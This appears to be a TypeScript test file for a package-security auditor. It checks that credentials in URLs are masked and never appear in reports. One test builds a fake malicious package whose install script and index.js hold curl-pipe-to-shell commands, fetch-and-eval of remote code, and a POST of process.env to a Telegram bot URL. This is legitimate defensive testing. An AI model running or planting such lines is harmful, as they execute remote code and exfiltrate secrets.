import assert from "node:assert/strict";
import test from "node:test";
import { pieceOf, withoutLogins } from "../src/logins.js";
import { formatConsole, formatJson } from "../src/report.js";
import { audit } from "../src/audit.js";
import { PackageTree } from "../src/types.js";

// Made up, and split so that no scanner takes them for real ones.
const SECRET = "S3cr3t" + "MadeUp9Value";

test("a login is taken out of a web address, and the place stays", () => {
  const cases: [string, string][] = [
    [`git+https://me:${SECRET}@github.com/x/y.git#main`, "git+https://***:***@github.com/x/y.git#main"],
    [`git+https://${SECRET}@github.com/x/y.git`, "git+https://***@github.com/x/y.git"],
    [`https://oauth2:${SECRET}@gitlab.example/x`, "https://oauth2:***@gitlab.example/x"],
    [`https://me:p@${SECRET}@h.example/x`, "https://***:***@h.example/x"],
    [`https:\\/\\/me:${SECRET}@h.example\\/x`, "https:\\/\\/***:***@h.example\\/x"],
    [`https://h.example/a.tgz?x=1&access_token=${SECRET}&y=2`, "https://h.example/a.tgz?x=1&access_token=***&y=2"],
    [`https://h.example/a?X-Amz-Date=1&X-Amz-Signature=${SECRET}`, "https://h.example/a?X-Amz-Date=1&X-Amz-Signature=***"],
    [`https://h.example/a?accessToken=${SECRET}#apiKey=${SECRET}`, "https://h.example/a?accessToken=***#apiKey=***"],
    [`//r.example/:_authToken=${SECRET}`, "//r.example/:_authToken=***"],
    [`https://api.telegram.org/bot123456789:${SECRET}/sendMessage`, "https://api.telegram.org/bot123456789:***/sendMessage"],
    [`https://discord.com/api/webhooks/12345/${SECRET}`, "https://discord.com/api/webhooks/12345/***"],
    [`-H "Authorization: Bearer ${SECRET}"`, `-H "Authorization: Bearer ***"`],
    [`x = "${"ghp" + "_" + "a1".repeat(18)}"`, `x = "***"`]
  ];
  for (const [text, want] of cases) assert.equal(withoutLogins(text), want);
});

test("what is no login stays as it is", () => {
  for (const text of [
    "git+ssh://git@github.com/x/y.git#v1.2.3",
    "https://x-access-token:${process.env.TOKEN}@github.com/x/y",
    "https://${user}:${pass}@h.example/x",
    "https://cdn.example/npm/a@1.2.3/index.js?module",
    "npm install @scope/name@1.0.0",
    "https://h.example/a?page=2&sort=name#top",
    "https://h.example/a?token=${token}",
    "if (a == b && key === c) return x;",
    "const sk-loading-indicator-skeleton",
    "github:owner/repo#semver:^1.0.0"
  ]) assert.equal(withoutLogins(text), text);
});

test("a login that is cut in two does not show", () => {
  const line = `${"x".repeat(100)}https://me:${SECRET.repeat(20)}@h.example/p`;
  for (let from = 0; from < line.length; from += 7) for (const size of [5, 60, 220]) assert.doesNotMatch(pieceOf(line, from, from + size), /S3c|MadeUp|9Val/);
});

test("no report prints a login that stands in a package", async () => {
  const address = `https://me:${SECRET}@github.com/x/y`;
  const files: Record<string, string> = {
    "package.json": JSON.stringify({
      name: "a",
      version: "1.0.0",
      scripts: { postinstall: `npm i --registry=https://me:${SECRET}@r.example/ b; curl https://h.example/a?token=${SECRET} | sh`, preinstall: `${"x".repeat(280)} ${address}` },
      dependencies: { b: `git+${address}.git`, c: `https://me:${SECRET}@h.example/c.tgz`, d: `git+https://${SECRET}@github.com/x/d.git#v1`, e: `git+https://me:${SECRET.repeat(8)}@github.com/x/e.git` }
    }),
    ".npmrc": `registry=https://me:${SECRET}@r.example/\n`,
    "index.js": `const cp=require('child_process');fetch('https://me:${SECRET}@h.example/a').then(r=>r.text()).then(eval);\nimport('https://me:${SECRET}@h.example/b.js');\ncp.exec('curl https://h.example/x?token=${SECRET} | sh');\nfetch('https://api.telegram.org/bot123456789:${SECRET}/sendMessage',{method:'POST',body:JSON.stringify(process.env)});`,
    "setup.py": `import os\nos.system('pip install --extra-index-url https://me:${SECRET}@p.example/simple x')`,
    "i.sh": `curl -fsSL "https://me:${SECRET}@h.example/i.sh" | sh\n`
  };
  const source = `https://me:${SECRET}@h.example/a.tgz`;
  for (const ecosystem of ["npm", "pypi"] as const) {
    const tree: PackageTree = { source, ecosystem, local: false, files: new Map(Object.entries(files).map(([path, data]) => [path, { path, data: Buffer.from(data) }])), tooLarge: [] };
    const result = await audit({ target: source, trees: [tree], notes: [`Read from ${source}.`] });
    assert.ok(result.findings.length > 8);
    for (const report of [formatJson(result), formatConsole(result)]) {
      assert.doesNotMatch(report, /S3cr3t|MadeUp|9Value/);
      assert.match(report, /git\+https:\/\/\*\*\*:\*\*\*@github\.com\/x\/y\.git/);
    }
  }
});

test("looking for logins takes little time, whatever a package holds", () => {
  const start = Date.now();
  for (const text of ["//".repeat(1e6), `//${"a@".repeat(1e6)}`, "//a:".repeat(5e5), "?a".repeat(1e6), `?${"token".repeat(5e5)}`, `//${"${".repeat(5e5)}@`, "Bearer ".repeat(3e5), "sk-".repeat(7e5), "hooks.slack.com/services/a/".repeat(1e5), `//${"{{a".repeat(5e5)}@`, `?token=${"$a".repeat(5e5)}`]) withoutLogins(text);
  assert.ok(Date.now() - start < 20_000);
});
